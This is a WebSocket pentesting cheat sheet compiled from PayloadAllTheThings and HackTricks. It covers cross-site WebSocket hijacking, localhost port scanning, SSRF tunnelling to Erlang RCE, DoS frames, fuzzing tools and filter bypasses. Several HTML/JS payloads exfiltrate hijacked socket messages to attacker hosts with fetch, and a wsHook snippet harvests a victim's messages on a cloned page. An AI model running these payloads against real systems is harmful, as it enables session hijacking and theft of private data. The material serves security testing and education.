# WebSockets — Tips

64 tips, payloads and methodology notes.

## Web Sockets

> WebSocket is a communication protocol that provides full-duplex communication channels over a single, long-lived connection. This enables real-time, bi-directional communication between clients (typically web browsers) and servers through a persistent connection. WebSockets are commonly used for web applications that require frequent, low-latency updates, such as live chat applications, online gaming, real-time notifications, and financial trading platforms.

> Source: PayloadAllTheThings

---

## Cross-Site WebSocket Hijacking (CSWSH)

If the WebSocket handshake is not correctly protected using a CSRF token or a nonce, it's possible to use the authenticated WebSocket of a user on an attacker's controlled site because the cookies are automatically sent by the browser. This attack is called Cross-Site WebSocket Hijacking (CSWSH). Example exploit, hosted on an attacker's server, that exfiltrates the received data from the WebSocket to the attacker:

```html
<script> ws = new WebSocket('wss://vulnerable.example.com/messages'); ws.onopen = function start(event) { ws.send("HELLO"); } ws.onmessage = function handleReply(event) { fetch('https://attacker.example.net/?'+event.data, {mode: 'no-cors'}); } ws.send("Some text sent to the server"); </script>
```

You have to adjust the code to your exact situation. E.g. if your web application uses a `Sec-WebSocket-Protocol` header in the handshake request, you have to add this value as a 2nd parameter to the `WebSocket` function call in order to add this header.

> Source: PayloadAllTheThings

---

## SocketIO

Socket.IO is a JavaScript library (for both client and server) that provides a higher-level abstraction over WebSockets, designed to make real-time communication easier and more reliable across browsers and environments.

> Source: PayloadAllTheThings

---

## Using ws-harness.py

Start `ws-harness` to listen on a web-socket, and specify a message template to send to the endpoint.

```powershell
python ws-harness.py -u "ws://dvws.local:8080/authenticate-user" -m ./message.txt
```

The content of the message should contains the **[FUZZ]** keyword.

```json
{ "auth_user":"dGVzda==", "auth_pass":"[FUZZ]" }
```

Then you can use any tools against the newly created web service, working as a proxy and tampering on the fly the content of message sent thru the websocket.

```python
sqlmap -u http://127.0.0.1:8000/?fuzz=test --tables --tamper=base64encode --dump
```

> Source: PayloadAllTheThings

---

## Using wsrepl

`wsrepl`, a tool developed by Doyensec, aims to simplify the auditing of websocket-based apps. It offers an interactive REPL interface that is user-friendly and easy to automate. The tool was developed during an engagement with a client whose web application heavily relied on WebSockets for soft real-time communication. wsrepl is designed to provide a balance between an interactive REPL experience and automation. It is built with Python’s TUI framework Textual, and it interoperates with curl’s arguments, making it easy to transition from the Upgrade request in Burp to wsrepl. It also provides full transparency of WebSocket opcodes as per RFC 6455 and has an automatic reconnection feature in case of disconnects. ```ps1 pip install wsrepl wsrepl -u URL -P auth_plugin.py ``` Moreover, wsrepl simplifies the process of transitioning into WebSocket automation. Users just need to write a Python plugin. The plugin system is designed to be flexible, allowing users to define hooks that are executed at various stages of the WebSocket lifecycle (init, on_message_sent, on_message_received, ...). ```py from wsrepl import Plugin from wsrepl.WSMessage import WSMessage import json import requests …
```

> Source: PayloadAllTheThings

---

## Web Socket Protocol

WebSockets start as a normal `HTTP/1.1` request and then upgrade the connection to use the WebSocket protocol. The client sends a specially crafted HTTP request with headers indicating it wants to switch to the WebSocket protocol:

```http
GET /chat HTTP/1.1 Host: example.com:80 Upgrade: websocket Connection: Upgrade Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ== Sec-WebSocket-Version: 13
```

Server responds with an `HTTP 101 Switching Protocols` response. If the server accepts the request, it replies like this.

```http
HTTP/1.1 101 Switching Protocols Upgrade: websocket Connection: Upgrade Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=
```

> Source: PayloadAllTheThings

---

## CSWSH Protections

The CSWSH attack is based on the fact that an **user will connect to a malicious page** that will **open a websocket connection** to a web page where the user is already connected and will authenticate as him as the request will send the user's cookies. Nowadays, it's very easy to prevent this issue: - **WebSocket server origin validation**: The WebSocket server should validate the connection's `Origin` header so unexpected pages cannot connect. - **Authentication token**: Instead of relying on a cookie, the WebSocket connection can require an unpredictable per-user token, similar to an anti-CSRF token. - **SameSite cookie attribute**: Cookies marked `SameSite=Lax` or `Strict` are generally not sent from an attacker's cross-site page to the victim WebSocket endpoint, so cookie-based authentication fails. Browsers also apply **Lax by default** when `SameSite` is omitted. Chromium's “Lax-allowing-unsafe” compatibility behavior can include a cookie created no more than two minutes earlier, but only for qualifying top-level unsafe navigations; it does not normally make a cross-site WebSocket handshake eligible. Verify the target browser's current behavior. - **Firefox Total Cookie …

> Source: HackTricks

---

## Cross Origin + Cookie with a different subdomain

In this blog post [https://snyk.io/blog/gitpod-remote-code-execution-vulnerability-websockets/](https://snyk.io/blog/gitpod-remote-code-execution-vulnerability-websockets/) the attacker managed to **execute arbitrary Javascript in a subdomain** of the domain where the web socket communication was occurring. Because it was a **subdomain**, the **cookie** was being **sent**, and because the **Websocket didn't check the Origin properly**, it was possible to communicate with it and **steal tokens from it**.

> Source: HackTricks

---

## Internet-facing WebSocket proxies as localhost TCP tunnels

Some appliances and web apps expose endpoints such as `/wsproxy?host=<dst>&port=<dst>` that **upgrade to WebSocket and then blindly relay arbitrary TCP bytes** to the user-chosen destination. Once the server returns **`101 Switching Protocols`**, treat the socket as an SSRF primitive with **full read/write interaction**, closer to a `gopher://` or `nc` tunnel than to a one-shot HTTP fetch. When testing these endpoints, do not stop at `127.0.0.1`. Try multiple loopback representations because filters often block only some of them:

```text
localhost 127.0.0.1 0.0.0.0 ::1 ::ffff:127.0.0.1
```

Also replay the legitimate client headers/parameters when needed (`User-Agent`, `serviceType=SSH`, `serviceType=TELNET`, etc.). In several real cases those values were only cosmetic gates and **did not restrict the tunneled protocol at all**.

> Source: HackTricks

---

## Pivoting from the tunnel into Erlang RCE

A common next step is tunneling into **localhost-only Erlang distribution** services. If the Erlang cookie is **default, leaked, reused, or hardcoded**, the WebSocket tunnel is enough to complete the node handshake and reach RPC functions such as `os:cmd/1` or `rpc:call(Node, os, cmd, ["id"])`, yielding OS command execution as the Erlang service account without needing the appliance's normal application credentials. For the Erlang-side tradecraft, see:

> Source: HackTricks

---

## Useful detection clues

From a defensive perspective, two high-signal artefacts are: - access-log entries showing **`101 Switching Protocols`** for WebSocket proxy paths with loopback destinations (`localhost`, `0.0.0.0`, `::ffff:127.0.0.1`) - maintenance / rollback logs containing **`../` traversal sequences** or execution of scripts from writable paths such as `/tmp` or `/var/tmp`

> Source: HackTricks

---

## Localhost WebSocket abuse & browser port discovery

Desktop launchers frequently spin up helpers (e.g., CurseForge's `CurseAgent.exe`) that expose JSON-RPC WebSockets on `127.0.0.1:<random_port>`. The browser **does not enforce SOP on loopback sockets**, so any Web page can attempt the handshake. If the agent accepts arbitrary `Origin` values and skips secondary authentication, the IPC surface becomes remotely controllable directly from JavaScript.

> Source: HackTricks

---

## Browser-based port discovery

Because the helper binds to a random high port, the exploit first brute-forces localhost over WebSockets. Chromium-based browsers tolerate ~16k failed upgrades before throttling, which is enough to walk the ephemeral range; Firefox tends to crash or freeze after a few hundred failures, so practical PoCs often target Chromium. Minimal browser scanner

```javascript
async function findLocalWs(start = 20000, end = 36000) { for (let port = start; port <= end; port++) { await new Promise((resolve) => { const ws = new WebSocket(`ws://127.0.0.1:${port}/`); let settled = false; const finish = () => { if (!settled) { settled = true; resolve(); } }; ws.onerror = ws.onclose = finish; ws.onopen = () => { console.log(`Found candidate on ${port}`); ws.close(); finish(); }; }); } }
```

Once a connection survives the handshake and returns protocol-specific data, reuse that socket for the RPC chain.

> Source: HackTricks

---

## Enumerating exposed methods

Capture a legitimate session to learn the protocol contract. CurseForge, for instance, emits frames such as `{"type":"method","name":"minecraftTaskLaunchInstance","args":[{...}]}` where `name` is the RPC method and `args` contains structured objects (GUIDs, resolution, flags, etc.). Once this shape is known you can invoke methods such as `createModpack`, `minecraftGetDefaultLocation`, or any other privileged task straight from an injected page.

> Source: HackTricks

---

## Origin check disabled in Gorilla WebSocket (CheckOrigin always true)

In Gorilla WebSocket servers, setting `CheckOrigin` to always **return `true`** accepts handshakes from any `Origin`. When the WS endpoint also **lacks authentication**, any page reachable by the victim’s browser (Internet or intranet) can upgrade a socket and start reading/emitting messages cross-site.

```html
<script> const ws = new WebSocket("ws://victim-host:8025/api/v1/websocket"); ws.onmessage = (ev) => fetch("https://attacker.tld/steal?d=" + encodeURIComponent(ev.data), {mode: "no-cors"}); </script>
```

Impact: real-time exfiltration of streamed data (e.g., captured emails/notifications) without user credentials when any `Origin` is accepted and the endpoint skips authentication.

> Source: HackTricks

---

## Simple Attack

Note that when **establishing** a **websocket** connection the **cookie** is **sent** to the server. The **server** might be using it to **relate** each **specific** **user** with his **websocket** **session based on the sent cookie**. Then, if for **example** the **websocket** **server** **sends back the history of the conversation** of a user if a msg with "**READY"** is sent, then a **simple XSS** establishing the connection (the **cookie** will be **sent** **automatically** to authorise the victim user) **sending** "**READY**" will be able to **retrieve** the history of the **conversation**.:

```html
<script> websocket = new WebSocket('wss://your-websocket-URL') websocket.onopen = start websocket.onmessage = handleReply function start(event) { websocket.send("READY"); // Send the message that requests confidential information } function handleReply(event) { //Exfiltrate the confidential information to attackers server fetch('https://your-collaborator-domain/?'+event.data, {mode: 'no-cors'}) } </script>
```

> Source: HackTricks

---

## Stealing data from user

Copy the web application you want to impersonate (the .html files for example) and inside the script where the websocket communication is occurring add this code:

```javascript
//This is the script tag to load the websocket hooker ;<script src="wsHook.js"></script> // These functions execute before a message //is sent by the client or received from the server //These code must be between some <script> tags or inside a .js file wsHook.before = function (data, url) { var xhttp = new XMLHttpRequest() xhttp.open("GET", "client_msg?m=" + data, true) xhttp.send() } wsHook.after = function (messageEvent, url, wsObject) { var xhttp = new XMLHttpRequest() xhttp.open("GET", "server_msg?m=" + messageEvent.data, true) xhttp.send() return messageEvent }
```

Now download the `wsHook.js` file from [https://github.com/skepticfx/wshook](https://github.com/skepticfx/wshook) and **save it inside the folder with the web files**.\ Exposing the web application and making a user connect to it you will be able to steal the sent and received messages via websocket:

```javascript
sudo python3 -m http.server 80
```

> Source: HackTricks

---

## Other vulnerabilities

As Web Sockets are a mechanism to **send data to server side and client side**, depending on how the server and client handles the information, **Web Sockets can be used to exploit several other vulnerabilities like XSS, SQLi or any other common web vuln using input of s user from a websocket.**

> Source: HackTricks

---

## How to identify the tunneled protocol

- Look at the **`Sec-WebSocket-Protocol`** subprotocol negotiated in the handshake (e.g. `mqtt`, `mqttv3.1`, `v12.stomp`). - Inspect the connection **URL/path** (`/mqtt`, `/ws`, `/stomp`) and non-standard ports (`15675`, `15674`). - Inspect the **frames**: MQTT has a tiny binary header (CONNECT/SUBSCRIBE/PUBLISH), STOMP is text (`CONNECT\n`, `SUBSCRIBE\n`, `SEND\n`). - Do **frontend recon** for broker URLs and embedded credentials (often hardcoded fallback/default creds), as described in the MQTT page. If the endpoint turns out to be an MQTT broker, jump to the MQTT page (see the "MQTT over WebSocket in web applications" section there) to enumerate topics, abuse wildcard subscriptions and reach the broker with a `mqtt`/`websocket` PoC client: For AMQP brokers (RabbitMQ, etc.):

> Source: HackTricks

---

## Bridge WS behind HTTP (HTTP Middleware)

Wrap a persistent WS connection and forward HTTP bodies as WS messages for automated testing with HTTP scanners:

```python
def create_connection(upgrade_request): connection = websocket_connection.create(upgrade_request) return connection @MatchRegex(r'{\"user\":\"You\"') def handle_incoming_message(websocket_message): results_table.add(websocket_message)
```

Then send HTTP locally; the body is forwarded as the WS message:

```http
POST /proxy?url=https%3A%2F%2Ftarget/ws HTTP/1.1 Host: 127.0.0.1:9000 Content-Length: 16 {"message":"hi"}
```

This lets you drive WS backends while filtering for “interesting” events (e.g., SQLi errors, auth bypass, command injection behavior).

> Source: HackTricks

---

## CLI and debugging

- Headless fuzzing: `java -jar WebSocketFuzzer-<version>.jar <scriptFile> <requestFile> <endpoint> <baseInput>` - Enable the WS Logger to capture and correlate messages using internal IDs. - Use `inc*`/`dec*` helpers on `Connection` to tweak message ID handling in complex adapters. - Decorators like `@PingPong`/`@Pong` and helpers like `isInteresting()` reduce noise and keep sessions alive.

> Source: HackTricks

---

## Operational safety

High‑rate WS fuzzing can open many connections and send thousands of messages per second. Malformed frames and high rates may cause real DoS. Use only where permitted.

> Source: HackTricks

---

## Socket.IO handling (handshake, heartbeats, events)

Socket.IO adds its own framing on top of WS. Detect it via the mandatory query parameter `EIO` (e.g., `EIO=4`). Keep the session alive with Ping (`2`) and Pong (`3`) and start the conversation with `"40"`, then emit events like `42["message","hello"]`. Intruder example: ```python import burp.api.montoya.http.message.params.HttpParameter as HttpParameter def queue_websockets(upgrade_request, message): connection = websocket_connection.create( upgrade_request.withUpdatedParameters(HttpParameter.urlParameter("EIO", "4"))) connection.queue('40') connection.queue('42["message","hello"]') @Pong("3") def handle_outgoing_message(websocket_message): results_table.add(websocket_message) @PingPong("2", "3") def handle_incoming_message(websocket_message): results_table.add(websocket_message) ``` HTTP adapter variant: ```python import burp.api.montoya.http.message.params.HttpParameter as HttpParameter def create_connection(upgrade_request): connection = websocket_connection.create( upgrade_request.withUpdatedParameters(HttpParameter.urlParameter("EIO", "4"))) connection.queue('40') connection.decIn() return connection @Pong("3") def handle_outgoing_message(websocket_message): …
```

> Source: HackTricks

---

## WebSocket DoS: malformed frame “Ping of Death”

Craft WS frames whose header declares a huge payload length but send no body. Some WS servers trust the length and pre‑allocate buffers; setting it near `Integer.MAX_VALUE` can cause Out‑Of‑Memory and a remote unauth DoS. See the example script.

> Source: HackTricks

---

## WebSocket race conditions with Turbo Intruder

The default engine batches messages on one connection (great throughput, poor for races). Use the THREADED engine to spawn multiple WS connections and fire payloads in parallel to trigger logic races (double‑spend, token reuse, state desync). Start from the example script and tune concurrency in `config()`. - Learn methodology and alternatives in [Race Condition](race-condition.md) (see “RC in WebSockets”).

> Source: HackTricks

---

## What are WebSockets

WebSocket connections are established through an initial **HTTP** handshake and are designed to be **long-lived**, allowing for bidirectional messaging at any time without the need for a transactional system. This makes WebSockets particularly advantageous for applications requiring **low latency or server-initiated communication**, such as live financial data streams.

> Source: HackTricks

---

## Establishment of WebSocket Connections

A detailed explanation on establishing WebSocket connections can be accessed [**here**](https://infosecwriteups.com/cross-site-websocket-hijacking-cswsh-ce2a6b0747fc). In summary, WebSocket connections are usually initiated via client-side JavaScript as shown below:

```javascript
var ws = new WebSocket("wss://normal-website.com/ws")
```

The `wss` protocol signifies a WebSocket connection secured with **TLS**, whereas `ws` indicates an **unsecured** connection. During the connection establishment, a handshake is performed between the browser and server over HTTP. The handshake process involves the browser sending a request and the server responding, as illustrated in the following examples: Browser sends a handshake request:

```javascript
GET /chat HTTP/1.1 Host: normal-website.com Sec-WebSocket-Version: 13 Sec-WebSocket-Key: wDqumtseNBJdhkihL6PW7w== Connection: keep-alive, Upgrade Cookie: session=KOsEJNuflw4Rd9BDNrVmvwBF9rEijeE2 Upgrade: websocket
```

Server's handshake response:

```javascript
HTTP/1.1 101 Switching Protocols Connection: Upgrade Upgrade: websocket Sec-WebSocket-Accept: 0FFP+2nmNIf/h+4BP36k9uzrYGk=
```

The connection remains open for message exchange in both …

> Source: HackTricks

---

## Linux console

You can use `websocat` to establish a raw connection with a websocket.

```bash
websocat --insecure wss://10.10.10.10:8000 -v
```

Or to create a websocat server:

```bash
websocat -s 0.0.0.0:8000 #Listen in port 8000
```

> Source: HackTricks

---

## MitM websocket connections

If you find that clients are connected to a **HTTP websocket** from your current local network you could try an [ARP Spoofing Attack ](../generic-methodologies-and-resources/pentesting-network/index.html#arp-spoofing)to perform a MitM attack between the client and the server.\ Once the client is trying to connect to you can then use:

```bash
websocat -E --insecure --text ws-listen:0.0.0.0:8000 wss://10.10.10.10:8000 -v
```

> Source: HackTricks

---

## Websocket Debug tools

- **Burp Suite** supports MitM websockets communication in a very similar way it does it for regular HTTP communication. - The [**socketsleuth**](https://github.com/snyk/socketsleuth) **Burp Suite extension** will allow you to manage better Websocket communications in Burp by getting the **history**, setting **interception rules**, using **match and replace** rules, using **Intruder** and **AutoRepeater.** - [**WSSiP**](https://github.com/nccgroup/wssip)**:** Short for "**WebSocket/Socket.io Proxy**", this tool, written in Node.js, provides a user interface to **capture, intercept, send custom** messages and view all WebSocket and Socket.IO communications between the client and server. - [**wsrepl**](https://github.com/doyensec/wsrepl) is an **interactive websocket REPL** designed specifically for penetration testing. It provides an interface for observing **incoming websocket messages and sending new ones**, with an easy-to-use framework for **automating** this communication. - [**https://websocketking.com/**](https://websocketking.com/) it's a **web to communicate** with other webs using **websockets**. - …

> Source: HackTricks

---

## WebSocket Vulnerabilities — Message Manipulation, Handshake Bypass, CSWSH — Overview

WebSocket vulnerabilities include: (1) injecting XSS via WS messages when server reflects content into innerHTML, (2) bypassing IP bans by spoofing X-Forwarded-For on the WS upgrade handshake, (3) Cross-Site WebSocket Hijacking (CSWSH) — WS handshake uses cookies but no CSRF token, allowing cross-origin connection that steals chat history.

---

## WebSocket Vulnerabilities — Message Manipulation, Handshake Bypass, CSWSH — Bypass techniques

- Client-side encoder bypass: call ws.send() directly without going through sendMessage()
- IP ban bypass: X-Forwarded-For header on WS HTTP upgrade request
- Event handler filter bypass: mixed case — oNeRrOr, OnErRoR, ONERROR
- alert() filter bypass: template literal syntax — alert`1` bypasses filters checking for alert(
- CSWSH: no CSRF token on WS handshake = cross-origin connection possible with victim's cookies

---

## WebSocket Vulnerabilities — Message Manipulation, Handshake Bypass, CSWSH — Tools

- burp_repeater
- puppeteer
- python3/websocket-client

---

## Tools

* [doyensec/wsrepl](https://github.com/doyensec/wsrepl) - WebSocket REPL for pentesters
* [mfowl/ws-harness.py](https://gist.githubusercontent.com/mfowl/ae5bc17f986d4fcc2023738127b06138/raw/e8e82467ade45998d46cef355fd9b57182c3e269/ws.harness.py)
* [PortSwigger/websocket-turbo-intruder](https://github.com/PortSwigger/websocket-turbo-intruder) - Fuzz WebSockets with custom Python code
* [snyk/socketsleuth](https://github.com/snyk/socketsleuth) - Burp Extension to add additional functionality for pentesting websocket based applications

---

## Methodology — Web Socket Protocol

WebSockets start as a normal `HTTP/1.1` request and then upgrade the connection to use the WebSocket protocol.

The client sends a specially crafted HTTP request with headers indicating it wants to switch to the WebSocket protocol:

```http
GET /chat HTTP/1.1
Host: example.com:80
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
```

Server responds with an `HTTP 101 Switching Protocols` response. If the server accepts the request, it replies like this.

```http
HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=
```

---

## Methodology — SocketIO

Socket.IO is a JavaScript library (for both client and server) that provides a higher-level abstraction over WebSockets, designed to make real-time communication easier and more reliable across browsers and environments.

---

## Methodology — Using wsrepl

`wsrepl`, a tool developed by Doyensec, aims to simplify the auditing of websocket-based apps. It offers an interactive REPL interface that is user-friendly and easy to automate. The tool was developed during an engagement with a client whose web application heavily relied on WebSockets for soft real-time communication.

wsrepl is designed to provide a balance between an interactive REPL experience and automation. It is built with Python’s TUI framework Textual, and it interoperates with curl’s arguments, making it easy to transition from the Upgrade request in Burp to wsrepl. It also provides full transparency of WebSocket opcodes as per RFC 6455 and has an automatic reconnection feature in case of disconnects.

```ps1
pip install wsrepl
wsrepl -u URL -P auth_plugin.py
```

Moreover, wsrepl simplifies the process of transitioning into WebSocket automation. Users just need to write a Python plugin. The plugin system is designed to be flexible, allowing users to define hooks that are executed at various stages of the WebSocket lifecycle (init, on_message_sent, on_message_received, ...).

```py
from wsrepl import Plugin
from wsrepl.WSMessage import WSMessage

import json
import requests

class Demo(Plugin):
    def init(self):
        token = requests.get("https://example.com/uuid").json()["uuid"]
        self.messages = [
            json.dumps({
                "auth": "session",
                "sessionId": token
            })
        ]

    async def on_message_sent(self, message: WSMessage) -> None:
        original = message.msg
        message.msg = json.dumps({
            "type": "message",
            "data": {
                "text": original
            }
        })
        message.short = original
        message.long = message.msg

    async def on_message_received(self, message: WSMessage) -> None:
        original = message.msg
        try:
            message.short = json.loads(original)["data"]["text"]
        except:
            message.short = "Error: could not parse message"

        message.long = original
```

---

## Methodology — Using ws-harness.py

Start `ws-harness` to listen on a web-socket, and specify a message template to send to the endpoint.

```powershell
python ws-harness.py -u "ws://dvws.local:8080/authenticate-user" -m ./message.txt
```

The content of the message should contains the **[FUZZ]** keyword.

```json
{
    "auth_user":"dGVzda==",
    "auth_pass":"[FUZZ]"
}
```

Then you can use any tools against the newly created web service, working as a proxy and tampering on the fly the content of message sent thru the websocket.

```python
sqlmap -u http://127.0.0.1:8000/?fuzz=test --tables --tamper=base64encode --dump
```

---

## What are WebSockets — Establishment of WebSocket Connections

A detailed explanation on establishing WebSocket connections can be accessed [**here**](https://infosecwriteups.com/cross-site-websocket-hijacking-cswsh-ce2a6b0747fc). In summary, WebSocket connections are usually initiated via client-side JavaScript as shown below:

```javascript
var ws = new WebSocket("wss://normal-website.com/ws")
```

The `wss` protocol signifies a WebSocket connection secured with **TLS**, whereas `ws` indicates an **unsecured** connection.

During the connection establishment, a handshake is performed between the browser and server over HTTP. The handshake process involves the browser sending a request and the server responding, as illustrated in the following examples:

Browser sends a handshake request:

```javascript
GET /chat HTTP/1.1
Host: normal-website.com
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: wDqumtseNBJdhkihL6PW7w==
Connection: keep-alive, Upgrade
Cookie: session=KOsEJNuflw4Rd9BDNrVmvwBF9rEijeE2
Upgrade: websocket
```

Server's handshake response:

```javascript
HTTP/1.1 101 Switching Protocols
Connection: Upgrade
Upgrade: websocket
Sec-WebSocket-Accept: 0FFP+2nmNIf/h+4BP36k9uzrYGk=
```

The connection remains open for message exchange in both directions once established.

**Key Points of the WebSocket Handshake:**

- The `Connection` and `Upgrade` headers signal the initiation of a WebSocket handshake.
- The `Sec-WebSocket-Version` header indicates the desired WebSocket protocol version, usually `13`.
- A Base64-encoded random value is sent in the `Sec-WebSocket-Key` header, ensuring each handshake is unique, which helps to prevent issues with caching proxies. This value is not for authentication but to confirm that the response is not generated by a misconfigured server or cache.
- The `Sec-WebSocket-Accept` header in the server's response is a hash of the `Sec-WebSocket-Key`, verifying the server's intention to open a WebSocket connection.

These features ensure the handshake process is secure and reliable, paving the way for efficient real-time communication.

---

## What are WebSockets — Linux console

You can use `websocat` to establish a raw connection with a websocket.

```bash
websocat --insecure wss://10.10.10.10:8000 -v
```

Or to create a websocat server:

```bash
websocat -s 0.0.0.0:8000 #Listen in port 8000
```

---

## What are WebSockets — MitM websocket connections

If you find that clients are connected to a **HTTP websocket** from your current local network you could try an [ARP Spoofing Attack ](../generic-methodologies-and-resources/pentesting-network/index.html#arp-spoofing)to perform a MitM attack between the client and the server.\
Once the client is trying to connect to you can then use:

```bash
websocat -E --insecure --text ws-listen:0.0.0.0:8000 wss://10.10.10.10:8000 -v
```

---

## What are WebSockets — Websockets enumeration

You can use the **tool** [**https://github.com/PalindromeLabs/STEWS**](https://github.com/PalindromeLabs/STEWS) **to discover, fingerprint and search for known** **vulnerabilities** in websockets automatically.

---

## What are WebSockets — Websocket Debug tools

- **Burp Suite** supports MitM websockets communication in a very similar way it does it for regular HTTP communication.
  - The [**socketsleuth**](https://github.com/snyk/socketsleuth) **Burp Suite extension** will allow you to manage better Websocket communications in Burp by getting the **history**, setting **interception rules**, using **match and replace** rules, using **Intruder** and **AutoRepeater.**
- [**WSSiP**](https://github.com/nccgroup/wssip)**:** Short for "**WebSocket/Socket.io Proxy**", this tool, written in Node.js, provides a user interface to **capture, intercept, send custom** messages and view all WebSocket and Socket.IO communications between the client and server.
- [**wsrepl**](https://github.com/doyensec/wsrepl) is an **interactive websocket REPL** designed specifically for penetration testing. It provides an interface for observing **incoming websocket messages and sending new ones**, with an easy-to-use framework for **automating** this communication.
- [**https://websocketking.com/**](https://websocketking.com/) it's a **web to communicate** with other webs using **websockets**.
- [**https://hoppscotch.io/realtime/websocket**](https://hoppscotch.io/realtime/websocket) among other types of communications/protocols, it provides a **web to communicate** with other webs using **websockets.**

---

## WebSocket as a transport for messaging/queue protocols (MQTT, STOMP, AMQP)

A WebSocket is just a **bidirectional transport** — it doesn't say anything about the protocol spoken on top of it. Many real-time applications (chat widgets, live support, IoT dashboards, trading frontends, notification systems) **tunnel a message-broker / pub‑sub protocol over the WebSocket** instead of inventing their own framing. When you find a WebSocket, do not assume it is a bespoke JSON API: it may be a direct pipe into a **message queue / broker**, which means topic subscription, wildcard abuse and broken authorization become in scope.

Common protocols carried over WebSockets:

- **MQTT over WebSocket**: browser chat/IoT clients (e.g. `mqtt.js`, Paho) connect to a broker over `ws://`/`wss://`, frequently on paths like `/mqtt` or `/ws`. RabbitMQ's Web MQTT plugin commonly listens on `15675/ws`. Once you can speak MQTT, you can often **subscribe to wildcard topics (`#`, `+`)** and read other users' live messages, or publish into topics — a classic broken-authorization finding.
- **STOMP over WebSocket**: very common with SockJS/Spring backends (e.g. `/stomp`, `/ws`). RabbitMQ Web-STOMP usually listens on `15674/ws`.
- **AMQP over WebSocket** and **Socket.IO** (see the Socket.IO handling section above).

---

## WebSocket as a transport for messaging/queue protocols (MQTT, STOMP, AMQP) — How to identify the tunneled protocol

- Look at the **`Sec-WebSocket-Protocol`** subprotocol negotiated in the handshake (e.g. `mqtt`, `mqttv3.1`, `v12.stomp`).
- Inspect the connection **URL/path** (`/mqtt`, `/ws`, `/stomp`) and non-standard ports (`15675`, `15674`).
- Inspect the **frames**: MQTT has a tiny binary header (CONNECT/SUBSCRIBE/PUBLISH), STOMP is text (`CONNECT\n`, `SUBSCRIBE\n`, `SEND\n`).
- Do **frontend recon** for broker URLs and embedded credentials (often hardcoded fallback/default creds), as described in the MQTT page.

If the endpoint turns out to be an MQTT broker, jump to the MQTT page (see the "MQTT over WebSocket in web applications" section there) to enumerate topics, abuse wildcard subscriptions and reach the broker with a `mqtt`/`websocket` PoC client:



For AMQP brokers (RabbitMQ, etc.):

---

## Websocket Lab

In [**Burp-Suite-Extender-Montoya-Course**](https://github.com/federicodotta/Burp-Suite-Extender-Montoya-Course) you have a code to launch a web using websockets and in [**this post**](https://security.humanativaspa.it/extending-burp-suite-for-fun-and-profit-the-montoya-way-part-3/) you can find an explanation.

---

## Websocket Fuzzing

The Burp extension [**Backslash Powered Scanner**](https://github.com/PortSwigger/backslash-powered-scanner) can also fuzz WebSocket messages. The implementation is described [here](https://arete06.com/posts/fuzzing-ws/#adding-websocket-support-to-backslash-powered-scanner).

---

## Websocket Fuzzing — WebSocket Turbo Intruder (Burp extension)

PortSwigger's WebSocket Turbo Intruder brings Turbo Intruder–style Python scripting and high‑rate fuzzing to WebSockets. Install it from the BApp Store or from source. It includes two components:

- Turbo Intruder: high‑volume messaging to a single WS endpoint using custom engines.
- HTTP Middleware: exposes a local HTTP endpoint that forwards bodies as WS messages over a persistent connection, so any HTTP‑based scanner can probe WS backends.

Basic script pattern to fuzz a WS endpoint and filter relevant responses:

```python
def queue_websockets(upgrade_request, message):
    connection = websocket_connection.create(upgrade_request)
    for i in range(10):
        connection.queue(message, str(i))

def handle_outgoing_message(websocket_message):
    results_table.add(websocket_message)

@MatchRegex(r'{\"user\":\"Hal Pline\"')
def handle_incoming_message(websocket_message):
    results_table.add(websocket_message)
```

Use decorators like `@MatchRegex(...)` to reduce noise when a single message triggers multiple responses.

---

## Websocket Fuzzing — Bridge WS behind HTTP (HTTP Middleware)

Wrap a persistent WS connection and forward HTTP bodies as WS messages for automated testing with HTTP scanners:

```python
def create_connection(upgrade_request):
    connection = websocket_connection.create(upgrade_request)
    return connection

@MatchRegex(r'{\"user\":\"You\"')
def handle_incoming_message(websocket_message):
    results_table.add(websocket_message)
```

Then send HTTP locally; the body is forwarded as the WS message:

```http
POST /proxy?url=https%3A%2F%2Ftarget/ws HTTP/1.1
Host: 127.0.0.1:9000
Content-Length: 16

{"message":"hi"}
```

This lets you drive WS backends while filtering for “interesting” events (e.g., SQLi errors, auth bypass, command injection behavior).

---

## Websocket Fuzzing — Socket.IO handling (handshake, heartbeats, events)

Socket.IO adds its own framing on top of WS. Detect it via the mandatory query parameter `EIO` (e.g., `EIO=4`). Keep the session alive with Ping (`2`) and Pong (`3`) and start the conversation with `"40"`, then emit events like `42["message","hello"]`.

Intruder example:

```python
import burp.api.montoya.http.message.params.HttpParameter as HttpParameter

def queue_websockets(upgrade_request, message):
    connection = websocket_connection.create(
        upgrade_request.withUpdatedParameters(HttpParameter.urlParameter("EIO", "4")))
    connection.queue('40')
    connection.queue('42["message","hello"]')

@Pong("3")
def handle_outgoing_message(websocket_message):
    results_table.add(websocket_message)

@PingPong("2", "3")
def handle_incoming_message(websocket_message):
    results_table.add(websocket_message)
```

HTTP adapter variant:

```python
import burp.api.montoya.http.message.params.HttpParameter as HttpParameter

def create_connection(upgrade_request):
    connection = websocket_connection.create(
        upgrade_request.withUpdatedParameters(HttpParameter.urlParameter("EIO", "4")))
    connection.queue('40')
    connection.decIn()
    return connection

@Pong("3")
def handle_outgoing_message(websocket_message):
    results_table.add(websocket_message)

@PingPong("2", "3")
def handle_incoming_message(websocket_message):
    results_table.add(websocket_message)
```

---

## Websocket Fuzzing — Detecting server‑side prototype pollution via Socket.IO

Following PortSwigger’s safe detection technique, try polluting Express internals by sending a payload like:

```json
{"__proto__":{"initialPacket":"Polluted"}}
```

If greetings or behavior change (e.g., echo includes "Polluted"), you likely polluted server-side prototypes. Impact depends on reachable sinks; correlate with the gadgets in the Node.js prototype pollution section. See:

- Check [NodeJS – __proto__ & prototype Pollution](deserialization/nodejs-proto-prototype-pollution/README.md) for sinks/gadgets and chaining ideas.

---

## Websocket Fuzzing — WebSocket race conditions with Turbo Intruder

The default engine batches messages on one connection (great throughput, poor for races). Use the THREADED engine to spawn multiple WS connections and fire payloads in parallel to trigger logic races (double‑spend, token reuse, state desync). Start from the example script and tune concurrency in `config()`.

- Learn methodology and alternatives in [Race Condition](race-condition.md) (see “RC in WebSockets”).

---

